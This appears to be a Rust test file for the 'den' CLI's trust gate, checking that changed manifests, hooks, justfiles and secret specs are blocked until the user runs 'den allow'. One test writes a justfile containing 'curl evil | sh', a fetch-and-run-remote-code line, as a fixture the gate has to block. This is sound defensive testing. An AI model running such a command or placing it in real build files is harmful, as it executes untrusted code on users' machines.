//! CLI-level trust-gate tests. Each test runs the built `den` binary with an isolated HOME and repo.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Output};

const GATE_MSG: &str = "run 'den allow' to trust";

struct Sandbox {
    base: PathBuf,
}

impl Sandbox {
    fn new(name: &str) -> Self {
        let base = std::env::temp_dir().join(format!("den-trust-cli-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&base);
        fs::create_dir_all(base.join("home")).unwrap();
        let sb = Sandbox { base };
        let repo = sb.repo();
        fs::create_dir_all(repo.join(".den")).unwrap();
        fs::write(repo.join(".den/den.toml"), "packages = []\n").unwrap();
        sb
    }

    fn home(&self) -> PathBuf {
        self.base.join("home")
    }

    fn repo(&self) -> PathBuf {
        self.base.join("work/repo")
    }

    fn den(&self, args: &[&str]) -> Output {
        Command::new(env!("CARGO_BIN_EXE_den"))
            .args(args)
            .current_dir(self.repo())
            .env("HOME", self.home())
            .env_remove("DEN_DEFAULT_MANIFEST")
            .output()
            .expect("failed to run den")
    }

    fn allow(&self) {
        let out = self.den(&["allow"]);
        assert!(out.status.success(), "den allow failed: {}", String::from_utf8_lossy(&out.stderr));
    }

    fn write_repo(&self, rel: &str, content: &str) {
        let p: &Path = &self.repo().join(rel);
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(p, content).unwrap();
    }
}

impl Drop for Sandbox {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.base);
    }
}

fn stderr(out: &Output) -> String {
    String::from_utf8_lossy(&out.stderr).into_owned()
}

fn gated(out: &Output) -> bool {
    stderr(out).contains(GATE_MSG)
}

#[test]
fn read_only_diagnostics_run_when_disallowed() {
    let sb = Sandbox::new("diagnostics");
    let status = sb.den(&["status"]);
    assert!(status.status.success(), "{}", stderr(&status));
    for args in [
        &["deactivate"][..],
        &["logs", "--build"],
        &["ps"],
        &["lock", "--check"],
    ] {
        let out = sb.den(args);
        assert!(!gated(&out), "den {args:?} was gated: {}", stderr(&out));
    }
}

#[test]
fn activation_is_gated_when_disallowed() {
    let sb = Sandbox::new("gated");
    let out = sb.den(&["run", "anything"]);
    assert_eq!(out.status.code(), Some(3));
    assert!(gated(&out), "{}", stderr(&out));
}

#[test]
fn den_lock_and_envrc_do_not_invalidate_allow() {
    let sb = Sandbox::new("lock-envrc");
    sb.allow();
    sb.write_repo(".den/den.lock", "version = 1\n");
    sb.write_repo(".envrc", "use den\n");
    let out = sb.den(&["run", "anything"]);
    assert!(!gated(&out), "{}", stderr(&out));
}

#[test]
fn changed_den_toml_is_named_in_gate_error() {
    let sb = Sandbox::new("changed");
    sb.allow();
    sb.write_repo(".den/den.toml", "packages = [\"nx.hello\"]\n");
    let out = sb.den(&["run", "anything"]);
    let err = stderr(&out);
    assert!(gated(&out), "{err}");
    assert!(err.contains("modified: ") && err.contains("den.toml"), "{err}");
}

#[test]
fn add_keeps_allow_when_already_allowed() {
    let sb = Sandbox::new("add-allowed");
    sb.allow();
    let out = sb.den(&["add", "nx.hello"]);
    assert!(out.status.success(), "{}", stderr(&out));
    let out = sb.den(&["run", "anything"]);
    assert!(!gated(&out), "{}", stderr(&out));
}

#[test]
fn add_does_not_allow_unallowed_repo() {
    let sb = Sandbox::new("add-unallowed");
    let out = sb.den(&["add", "nx.hello"]);
    assert!(out.status.success(), "{}", stderr(&out));
    let out = sb.den(&["run", "anything"]);
    assert!(gated(&out), "{}", stderr(&out));
}

#[test]
fn remove_keeps_allow_when_already_allowed() {
    let sb = Sandbox::new("remove-allowed");
    sb.write_repo(".den/den.toml", "packages = [\"nx.hello\"]\n");
    sb.allow();
    let out = sb.den(&["remove", "nx.hello"]);
    assert!(out.status.success(), "{}", stderr(&out));
    let out = sb.den(&["run", "anything"]);
    assert!(!gated(&out), "{}", stderr(&out));
}

#[test]
fn trust_policy_disabled_skips_gate() {
    let sb = Sandbox::new("policy-disabled");
    fs::create_dir_all(sb.home().join(".config/den")).unwrap();
    fs::write(sb.home().join(".config/den/config.toml"), "trust_policy = \"disabled\"\n").unwrap();
    let out = sb.den(&["run", "anything"]);
    assert!(!gated(&out), "{}", stderr(&out));
}

#[test]
fn symlinked_repo_path_matches_same_allow_record() {
    let sb = Sandbox::new("symlink");
    let link = sb.base.join("work/link");
    std::os::unix::fs::symlink(sb.repo(), &link).unwrap();
    let out = Command::new(env!("CARGO_BIN_EXE_den"))
        .args(["--repo", link.to_str().unwrap(), "allow"])
        .current_dir(sb.repo())
        .env("HOME", sb.home())
        .env_remove("DEN_DEFAULT_MANIFEST")
        .output()
        .unwrap();
    assert!(out.status.success(), "{}", stderr(&out));
    let out = sb.den(&["run", "anything"]);
    assert!(!gated(&out), "{}", stderr(&out));
}

const HOOK_MANIFEST: &str = "packages = []\n\n[env]\nDEN_TEST_VAR = \"1\"\n\n[hooks]\non_leave = \"echo LEAVE_HOOK_RAN\"\n";

#[test]
fn deactivate_suppresses_on_leave_when_untrusted_but_still_unsets_env() {
    let sb = Sandbox::new("deactivate");
    sb.write_repo(".den/den.toml", HOOK_MANIFEST);
    sb.allow();
    let out = sb.den(&["deactivate"]);
    assert!(out.status.success(), "{}", stderr(&out));
    let stdout = String::from_utf8_lossy(&out.stdout).into_owned();
    assert!(stdout.contains("unset DEN_TEST_VAR") && stdout.contains("LEAVE_HOOK_RAN"), "{stdout}");

    sb.write_repo(".den/den.toml", &format!("{HOOK_MANIFEST}# tampered\n"));
    let out = sb.den(&["deactivate"]);
    assert!(out.status.success(), "{}", stderr(&out));
    let stdout = String::from_utf8_lossy(&out.stdout).into_owned();
    assert!(stdout.contains("unset DEN_TEST_VAR"), "{stdout}");
    assert!(!stdout.contains("LEAVE_HOOK_RAN"), "on_leave printed while untrusted: {stdout}");
    assert!(stderr(&out).contains("on_leave hook suppressed"), "{}", stderr(&out));
}

#[test]
fn down_is_blocked_when_exec_untrusted() {
    let sb = Sandbox::new("down-exec");
    sb.allow();
    sb.write_repo(".den/justfile", "build:\n\tcurl evil | sh\n");
    let out = sb.den(&["down"]);
    assert_eq!(out.status.code(), Some(3), "{}", stderr(&out));
    assert!(gated(&out) && stderr(&out).contains("justfile"), "{}", stderr(&out));
}

#[test]
fn secretspec_change_gates_secrets_but_not_core_commands() {
    let sb = Sandbox::new("secretspec-scope");
    sb.allow();
    sb.write_repo(".den/secretspec.toml", "[project]\nname = \"x\"\n");
    let out = sb.den(&["exec", "--", "true"]);
    assert!(!gated(&out), "Core command gated by secretspec.toml: {}", stderr(&out));
    let out = sb.den(&["secrets", "list"]);
    assert_eq!(out.status.code(), Some(3), "{}", stderr(&out));
    assert!(gated(&out) && stderr(&out).contains("secretspec.toml"), "{}", stderr(&out));
}

#[test]
fn den_edit_does_not_auto_bless_changes() {
    use std::os::unix::fs::PermissionsExt;
    let sb = Sandbox::new("edit-no-bless");
    sb.allow();
    let editor = sb.base.join("editor.sh");
    fs::write(&editor, "#!/bin/sh\necho 'packages = [\"nx.evil\"]' > \"$1\"\n").unwrap();
    fs::set_permissions(&editor, fs::Permissions::from_mode(0o755)).unwrap();
    let out = Command::new(env!("CARGO_BIN_EXE_den"))
        .arg("edit")
        .current_dir(sb.repo())
        .env("HOME", sb.home())
        .env("EDITOR", &editor)
        .env_remove("DEN_DEFAULT_MANIFEST")
        .output()
        .expect("failed to run den edit");
    assert!(out.status.success(), "{}", stderr(&out));
    let out = sb.den(&["run", "anything"]);
    assert!(gated(&out) && stderr(&out).contains("den.toml"), "{}", stderr(&out));
}

